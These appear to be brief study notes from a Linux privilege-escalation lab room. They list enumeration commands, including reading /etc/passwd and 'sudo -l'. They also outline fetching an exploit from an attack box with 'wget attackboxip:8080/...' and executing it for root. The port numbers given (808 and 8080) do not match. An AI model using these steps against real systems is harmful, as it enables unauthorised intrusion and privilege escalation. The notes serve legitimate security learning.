# General linux commands and walkthrough from the priviledge escalation room

## enumeration
 `hostname` - retun the hostname of target system
 `uname -a` -  system information
 `/proc/version` - proc file system provides info about target system processes
 `/etc/issue` - contains some info about the operating sysytem
 `ps` - running processes - outputs pid, tty- Terminal type used, time, cmd- command/executable running
 `ps -a` - all running processes, `pa axjf`- view process tree, `ps aux`- show processes for all users`-a`, user that launched the process `-u`, processes that are not attached to a terminal `-x`.

`env` - show environment variables
`sudo -l` - show commands run using sudo
`ls` - list
`id` - general overview of users' priviledge level and group membership
`/etc/passwd` - readiung this file can be an easy way to discover users on a system'
`ifconfig` - network interfaces
`netstat` - exsisting interfaces and network routes
`find` - Searching the target system for info


## Running found exploits
`exploit db`
attack box- run a python http server
`python3 -m http.server 808` from the directory holdind the exploit code
run `wget attackboxip:8080/name_of_exploit` to download from the vulnerable machine
execute the exploit to gain root access


`sudo -l ` - check current situation related to root priviledges



